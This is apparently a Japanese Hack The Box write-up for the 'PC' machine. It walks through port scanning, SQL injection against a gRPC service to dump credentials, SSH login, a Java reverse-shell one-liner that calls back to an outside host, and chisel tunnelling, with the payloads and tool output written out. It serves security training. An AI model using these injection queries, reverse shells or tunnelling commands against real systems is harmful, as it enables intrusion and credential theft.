# Machine - PC

　Step0：

　　ターゲットドメインの確定->paper.htb

　Step1：

　　サブドメインの列挙 -> office.paper, chat.office.paper
　　
　Step2：

　　エンドポイントの抽出

　Step3：

　　パラメータの抽出

　Step4：

　　スキャンの開始
　　
## port scan

SSH と #gRPC(50051) のポートが開いている。
ポート全スキャンをしないと見つからなかった。 
「–min-rate」は1秒あたりに送信するパケット数を指定できて、多いほど調査が早い。

```text
┌──(kali㉿kali)-[~/htb/pc]
└─$ nmap -p- -sC -sV --min-rate 5000 10.10.11.214 -oN nmappc -Pn
# Nmap 7.91 scan initiated Fri Aug  4 20:38:07 2023 as: nmap -p- -sC -sV --min-rate 5000 -oN nmap.log -Pn pc.htb                         
Nmap scan report for pc.htb (10.10.11.214)                                                                                               
Host is up (0.26s latency).                                                                                                              
Not shown: 65533 filtered ports                                                                                                          
PORT      STATE SERVICE VERSION                                                                                                          
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)                                                     
| ssh-hostkey:                                                                                                                           
|   3072 91:bf:44:ed:ea:1e:32:24:30:1f:53:2c:ea:71:e5:ef (RSA)                                                                           
|   256 84:86:a6:e2:04:ab:df:f7:1d:45:6c:cf:39:58:09:de (ECDSA)                                                                          
|_  256 1a:a8:95:72:51:5e:8e:3c:f1:80:f5:42:fd:0a:28:1c (ED25519)                                                                        
50051/tcp open  unknown                                                                                                                  
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.o
rg/cgi-bin/submit.cgi?new-service :                                                                                                      
SF-Port50051-TCP:V=7.91%I=7%D=8/4%Time=64CD9A34%P=x86_64-pc-linux-gnu%r(NU           
```

## Access

### gRPCに繋いでみる。

[awsome gRPC](https://github.com/grpc-ecosystem/awesome-grpc#tools-gui)でgRPCのツールを探してみると[gRPC UI](https://github.com/fullstorydev/grpcui)がスターが多かったので、これを使ってみる。
postmanのgRPCバージョンのようなツールみたいだ。

httpアクセスする際は "-plaintext"と指定する必要があるみたいだ。
これで"http://127.0.0.1:34529/" にアクセスできる。
```text
┌──(kali㉿kali)-[~]
└─$ ./go/bin/grpcui pc.htb:50051
Failed to dial target host "pc.htb:50051": tls: first record does not look like a TLS handshake
                                                                   
┌──(kali㉿kali)-[~]
└─$ ./go/bin/grpcui -plaintext pc.htb:50051                    1 ⨯
gRPC Web UI available at http://127.0.0.1:34529/
/usr/bin/xdg-open: 882: www-browser: not found
/usr/bin/xdg-open: 882: links2: not found
/usr/bin/xdg-open: 882: elinks: not found
/usr/bin/xdg-open: 882: links: not found
/usr/bin/xdg-open: 882: lynx: not found
/usr/bin/xdg-open: 882: w3m: not found
xdg-open: no method available for opening 'http://127.0.0.1:34529/'
Failed to open browser: exit status 3                                                  
```

![[./assets/Pasted image 20230805105144.png]]


試しに、admin/adminでログインすると、成功した。

* Respoinse Data
{
  "message": "Your id is 487."
}

* Response Trailers
token	b'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoiYWRtaW4iLCJleHAiOjE2OTEyMzUwMTV9.kdnwvXSfzWYWWH9pqlCRijW6SkaVogtv13MwQI5WZaw'


#### BurpsuiteでリクエストをSQLiを探索

id部分にSQLiを仕込めないか調査する。
ハンバーガーボタンから"Copy to file"でファイルに書き込み、id部分をアスタリスクにする。
```
┌──(kali㉿kali)-[~/htb/pc]
└─$ cat req.burp
POST /invoke/SimpleApp.getInfo HTTP/1.1
Host: 127.0.0.1:34529
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:78.0) Gecko/20100101 Firefox/78.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/json
x-grpcui-csrf-token: X2p3CBN8l-1rJreHhgWCk8bPVGMFrHWKUkCv_K0qsCQ
X-Requested-With: XMLHttpRequest
Content-Length: 193
Origin: http://127.0.0.1:34529
Connection: close
Referer: http://127.0.0.1:34529/
Cookie: _grpcui_csrf_token=X2p3CBN8l-1rJreHhgWCk8bPVGMFrHWKUkCv_K0qsCQ

{"metadata":[{"name":"token","value":"eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoiYWRtaW4iLCJleHAiOjE2OTEyMTE0MTV9.995pxfzZ6tJ13SnctqasX53StHy30_w1ob52_SDbzks"}],"data":[{"id":"*"}]}
```


sqlmapを実行すると、UNION queryでSQLiできること、accountsテーブルにadminがあることがわかる。
ただadmin/adminはすでにわかっている・・・。
```
sqlmap -r req.burp  --batch --dump
...
    Type: UNION query
    Title: Generic UNION query (random number) - 3 columns
    Payload: {"metadata":[{"name":"token","value":"eyJ0eXAiOiJKV1QiL
CJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoiYWRtaW4iLCJleHAiOjE2OTEyMTE0MTV9
.995pxfzZ6tJ13SnctqasX53StHy30_w1ob52_SDbzks"}],"data":[{"id":"-2505
 UNION ALL SELECT CHAR(113,98,120,122,113)||CHAR(75,106,108,106,103,
104,75,78,90,122,83,104,111,73,70,67,82,80,118,76,71,66,98,116,67,68
,100,98,116,114,100,113,100,80,89,75,116,84,114,115)||CHAR(113,106,9
8,120,113)-- hQNJ"}]}
---
[20:54:01] [INFO] the back-end DBMS is SQLite
back-end DBMS: SQLite
[20:54:01] [INFO] fetching tables for database: 'SQLite_masterdb'
[20:54:01] [INFO] fetching columns for table 'accounts' 
[20:54:01] [INFO] fetching entries for table 'accounts'
Database: <current>
Table: accounts
[1 entry]
+----------+----------+
| password | username |
+----------+----------+
| admin    | admin    |
+----------+----------+
```


gRPC UIの画面にて、idに下記をリクエストを入れて
accountsテーブルのusernameカラム数を見てみると"2"だった。

```
123 union select count(username) from accounts

{
  "message": "2"
}
```

２ユーザー登録されているものの
gRPCのレスポンスとして、１行しか返せないようだ。

limit と offsetを使ってほしいところだけを取得すると
sau/HereIsYourPassWord1431 というID/PWの組み合わせが見つかった。
```
123 union select username from accounts limit 1 offset 1
{
  "message": "sau"
}

123 union select password from accounts limit 1 offset 0
{
  "message": "HereIsYourPassWord1431"
}

123 union select username from accounts limit 1 offset 1
{
  "message": "admin"
}

```

## Foothold

### SSHでアクセス

sau/HereIsYourPassWord1431 でSSHログインできた。
get user flag !

```
sau@pc:~$ id
uid=1001(sau) gid=1001(sau) groups=1001(sau)
```

### Reverse shellを試してみる。
ローカルマシン側で #netcat でリッスンさせる。
```text
//ローカルマシン
$ nc -lnvp 8000
```
[Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  に色々な言語のReverse Shellがあるので、これをサーバ側で実行させる。


```text
String host="10.0.0.1";
int port=8000;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

## 管理者権限を取得

### LinPEAS

権限昇格のための情報を収集する #LinPEAS [github](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS) を実行する。

```
# Output to file
./linpeas.sh -a > /dev/shm/linpeas.txt #Victim
less -r /dev/shm/linpeas.txt #Read with colors
```

53(DNS), 8000ポートが開いている。
```
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN      -   
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -   
tcp        0      0 127.0.0.1:8000          0.0.0.0:*               LISTEN      -   
tcp        0      0 0.0.0.0:9666            0.0.0.0:*               LISTEN      -   
tcp6       0      0 :::22                   :::*                    LISTEN      -   
tcp6       0      0 :::50051                :::*                    LISTEN      -  
```

```local
$ chisel server --reverse --port 1234
```

```victim
$ ./chisel client 10.10.14.14:1234 R:8080:172.17.0.1:8000
```